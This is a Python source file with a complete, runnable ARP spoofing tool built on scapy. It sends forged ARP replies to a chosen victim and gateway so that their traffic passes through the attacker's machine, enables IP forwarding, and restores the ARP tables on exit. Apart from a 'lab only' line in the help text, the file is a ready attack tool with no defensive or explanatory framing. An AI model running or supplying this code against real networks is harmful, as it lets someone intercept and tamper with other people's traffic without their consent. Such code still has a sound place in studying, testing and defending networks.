import argparse
import time
import sys
import os
import signal
import scapy.all as scapy

# ---------- Utilities for ip_forward ----------
IP_FORWARD_PATH = "/proc/sys/net/ipv4/ip_forward"

def get_ip_forward():
    try:
        with open(IP_FORWARD_PATH, "r") as f:
            return f.read().strip()
    except Exception:
        return None

def set_ip_forward(value: str):
    try:
        with open(IP_FORWARD_PATH, "w") as f:
            f.write(str(int(bool(int(value)))) if isinstance(value, str) else str(int(bool(value))))
        return True
    except Exception as e:
        return False

# ---------- CLI ----------
def get_args():
    parser = argparse.ArgumentParser(description="ARP spoof (lab only). Poison victim and gateway to create transparent MitM.")
    parser.add_argument('-t', '--target', required=True, help="Victim IP")
    parser.add_argument('-g', '--gateway', required=True, help="Gateway IP")
    parser.add_argument('-i', '--iface', required=True, help="Interface to send packets on (e.g. eth0)")
    parser.add_argument('-f', '--frequency', type=int, default=2, help="Seconds between spoof packets (default 2)")
    parser.add_argument('-v', '--verbose', action='store_true', help="Verbose output")
    return parser.parse_args()

# ---------- ARP helpers ----------
def resolve_mac(ip, iface=None, timeout=2):
    mac = scapy.getmacbyip(ip)
    if mac:
        return mac
    try:
        answered, _ = scapy.arping(ip, iface=iface, timeout=timeout, verbose=False)
        if answered:
            return answered[0][1].hwsrc
    except Exception:
        pass
    return None

def build_spoof_packet(target_ip, spoof_ip, iface=None):
    target_mac = resolve_mac(target_ip, iface=iface)
    if not target_mac:
        return None
    arp = scapy.ARP(op=2, pdst=target_ip, psrc=spoof_ip)
    ether = scapy.Ether(dst=target_mac)
    return ether / arp

def send_spoof(target_ip, spoof_ip, iface=None, verbose=False):
    pkt = build_spoof_packet(target_ip, spoof_ip, iface=iface)
    if not pkt:
        if verbose:
            print(f"[!] Unable to resolve MAC for {target_ip}; skipping spoof to it.")
        return False
    scapy.sendp(pkt, iface=iface, verbose=False)
    if verbose:
        print(f"[+] Sent spoof ARP: {target_ip} <- {spoof_ip} (Ether dst {pkt[scapy.Ether].dst})")
    return True

def restore_arp(destination_ip, source_ip, iface=None, verbose=False):
    dest_mac = resolve_mac(destination_ip, iface=iface)
    src_mac = resolve_mac(source_ip, iface=iface)
    if not dest_mac or not src_mac:
        if verbose:
            print(f"[!] Could not resolve MACs for restore: {destination_ip} or {source_ip}")
        return False
    packet = scapy.Ether(dst=dest_mac) / scapy.ARP(op=2, pdst=destination_ip, hwdst=dest_mac, psrc=source_ip, hwsrc=src_mac)
    scapy.sendp(packet, iface=iface, count=5, verbose=False)
    if verbose:
        print(f"[+] Sent restore ARP: {destination_ip} -> {source_ip} ({src_mac})")
    return True

# ---------- Main logic ----------
class ARPSpoofer:
    def __init__(self, target, gateway, iface, freq=2, verbose=False):
        self.target = target
        self.gateway = gateway
        self.iface = iface
        self.freq = freq
        self.verbose = verbose
        self.sent_count = 0
        self._running = False
        self.original_ip_forward = get_ip_forward()

    def enable_ip_forward(self):
        if self.original_ip_forward is None:
            if self.verbose:
                print("[!] Cannot read ip_forward; skipping enable.")
            return False
        if self.original_ip_forward.strip() == "1":
            if self.verbose:
                print("[*] ip_forward already enabled.")
            return True
        ok = set_ip_forward("1")
        if ok and self.verbose:
            print("[*] Enabled IP forwarding (wrote 1 to /proc/sys/net/ipv4/ip_forward).")
        return ok

    def disable_ip_forward(self):
        if self.original_ip_forward is None:
            return False
        # restore original value (0 or 1)
        ok = set_ip_forward(self.original_ip_forward.strip())
        if ok and self.verbose:
            print(f"[*] Restored ip_forward to {self.original_ip_forward.strip()}.")
        return ok

    def start(self):
        if os.geteuid() != 0:
            print("[!] This script must be run as root (sudo). Exiting.")
            sys.exit(1)
        if self.verbose:
            print(f"[*] Starting ARP spoofing: {self.target} <-> {self.gateway} on iface {self.iface}")
            print(f"[*] IP forwarding original value: {self.original_ip_forward}")
        self.enable_ip_forward()
        self._running = True
        try:
            while self._running:
                ok1 = send_spoof(self.target, self.gateway, iface=self.iface, verbose=self.verbose)
                ok2 = send_spoof(self.gateway, self.target, iface=self.iface, verbose=self.verbose)
                self.sent_count += (1 if ok1 else 0) + (1 if ok2 else 0)
                print("\r[*] Packets sent: " + str(self.sent_count), end="", flush=True)
                time.sleep(self.freq)
        except Exception as e:
            if self.verbose:
                print("\n[!] Exception in main loop:", e)
            self.stop()

    def stop(self):
        if not self._running:
            return
        if self.verbose:
            print("\n[*] Stopping ARP spoofing and restoring ARP tables...")
        try:
            restore_arp(self.gateway, self.target, iface=self.iface, verbose=self.verbose)
            restore_arp(self.target, self.gateway, iface=self.iface, verbose=self.verbose)
        except Exception as e:
            if self.verbose:
                print("[!] Exception during restore:", e)
        # restore ip_forward
        self.disable_ip_forward()
        self._running = False
        if self.verbose:
            print("[*] Stopped.")

# ---------- Signal handlers ----------
spoofer_instance = None

def handle_signal(signum, frame):
    global spoofer_instance
    if spoofer_instance:
        spoofer_instance._running = False
        spoofer_instance.stop()
    sys.exit(0)

signal.signal(signal.SIGINT, handle_signal)
signal.signal(signal.SIGTERM, handle_signal)

# ---------- Entry point ----------
def main():
    global spoofer_instance
    args = get_args()
    spoofer_instance = ARPSpoofer(target=args.target, gateway=args.gateway, iface=args.iface, freq=args.frequency, verbose=args.verbose)
    spoofer_instance.start()

if __name__ == "__main__":
    main()
